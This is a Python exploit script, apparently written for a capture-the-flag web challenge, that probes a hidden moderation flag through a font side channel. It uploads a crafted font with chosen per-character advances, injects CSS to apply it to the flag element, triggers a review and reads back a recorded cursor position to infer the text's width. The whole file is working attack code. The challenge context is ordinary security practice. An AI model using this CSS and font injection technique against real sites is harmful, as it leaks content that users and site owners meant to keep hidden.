#!/usr/bin/env python3
"""Probe the moderation flag text remotely: upload a font with chosen per-class
advances, set it as theme, run one review, read the recorded cursor sample.

W_text = (900 - x_rec) - 94   (calibrated: iframe_x = 94 + audit text width at 1280px)
"""
import requests
from gen_font import build
from review_measure import measure

WEB = 'https://web-cursor-parallax.challenges.bsides.shellmates.club'
DIGITS = set("0123456789")
LOWER = set("abcdefghijklmnopqrstuvwxyz")
PUNCT = set("{}_")

PROBES = {
    "digits": lambda c: 640 if c in DIGITS else 0,
    "lower": lambda c: 640 if c in LOWER else 0,
    "punct": lambda c: 640 if c in PUNCT else 0,
    "all1000": lambda c: 1000,
}


def run_probe(name, fn, video_id=57):
    path = f"probe_{name}.ttf"
    build(fn, path)
    user, pw = open('account.txt').read().split()
    s = requests.Session()
    s.post(WEB + '/login', data={'username': user, 'password': pw})
    with open(path, 'rb') as fh:
        r = s.post(f'{WEB}/studio/videos/{video_id}/assets',
                   files={'files': (path, fh.read(), 'font/ttf')})
    assert r.status_code == 200, r.status_code
    css = (f'@font-face{{font-family:probe;src:url(/assets/{video_id}/{path})}}'
           ' .audit-mark{font-family:probe !important}'
           ' html,body{overflow:hidden !important}'
           ' .review-attachment{flex-basis:1200px !important;width:1200px !important}'
           ' .review-attachment iframe{width:1200px !important}')
    res = measure(css, video_id=video_id)
    if res is None:
        print(name, "-> no move recorded")
        return None
    x, y, status = res
    W = (900 - x) - 94
    print(f"{name}: x={x} y={y} status={status} -> W_text≈{W}  chars≈{W/10.24:.2f}")
    return W


if __name__ == "__main__":
    import sys
    names = sys.argv[1:] or list(PROBES)
    for name in names:
        run_probe(name, PROBES[name])
